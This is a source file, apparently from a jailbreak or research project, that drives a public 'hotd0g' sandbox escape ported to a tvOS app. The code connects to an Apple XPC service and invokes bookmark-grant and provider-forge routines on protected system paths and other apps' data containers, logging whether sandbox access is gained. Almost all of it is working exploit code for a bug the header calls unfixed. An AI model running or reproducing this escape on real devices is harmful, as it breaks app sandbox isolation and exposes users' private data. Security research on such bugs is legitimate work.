/*
 * hotd0g.m - tvOS driver for the public "hotd0g" sandbox escape
 * (Simon Muench / lostfnm, GPL-3.0) ported to the tvOS 27.3 beta app.
 *
 * Upstream target: iOS 15.0 - 27.3 (RC), unfixed on 27.3. This file routes the
 * shim's logging into the app's file+UDP sink and drives a read-only capability
 * audit: connect to com.apple.siri.VoiceShortcuts.xpc, then attempt the escape's
 * `resolveBookmarkData` grant on a handful of paths the app sandbox denies
 * before/after. A false->true access flip == the escape working on tvOS.
 * The wrapper object (FPSandboxingURLWrapper) is accessed via KVC only, so the
 * absent FileProvider.framework on tvOS is not required to receive the token.
 */

#import <Foundation/Foundation.h>
#import "Hotd0gShim.h"

extern void tvos_ext_log(const char *s);

static void LogDict(NSString *tag, NSDictionary *d) {
    NSString *s = [NSString stringWithFormat:@"[HD] %@ => %@", tag ?: @"?", d ?: @{}];
    tvos_ext_log(s.UTF8String ? s.UTF8String : "");
}

static void GrantAndLog(NSString *path) {
    NSDictionary *r = hd_grant(path);
    NSDictionary *b = r[@"before"], *a = r[@"after"];
    NSString *s = [NSString stringWithFormat:
        @"[HD] GRANT %@: before(list=%@ rd=%@ wr=%@ n=%@) after(list=%@ rd=%@ wr=%@ n=%@) "
        @"gained=%@ handle=%@ cls=%@ stage=%@ err=%@",
        path,
        b[@"listable"], b[@"readable"], b[@"writable"], b[@"entryCount"],
        a[@"listable"], a[@"readable"], a[@"writable"], a[@"entryCount"],
        r[@"gainedAccess"], r[@"handle"], r[@"tokenClass"], r[@"stage"], r[@"error"]];
    tvos_ext_log(s.UTF8String ? s.UTF8String : "");
}

void run_hotd0g_escape(void) {
    hd_set_logger(^(NSString *line) { tvos_ext_log(line.UTF8String ? line.UTF8String : ""); });
    tvos_ext_log("[HD] ===== hotd0g escape run begin =====");

    LogDict(@"identity", hd_identity());
    LogDict(@"connect", hd_connect());

    /* path-bookmark route: the actual bug (resolveBookmarkData has no
     * allowFileBookmarksAccess gate). Watch for a false->true access flip. */
    GrantAndLog(@"/private/var/mobile/Library");
    GrantAndLog(@"/private/var/mobile/Library/Preferences");
    GrantAndLog(@"/private/var/mobile/Containers/Data/Application");

    /* provider-forge routes (need the FileProvider stack) */
    LogDict(@"photos_grant(Containers/Data/Application)",
            hd_photos_grant(@"/private/var/mobile/Containers/Data/Application"));
    LogDict(@"fid_grant(Library)", hd_fid_grant(@"/private/var/mobile/Library"));

    tvos_ext_log("[HD] ===== hotd0g escape run end =====");
}
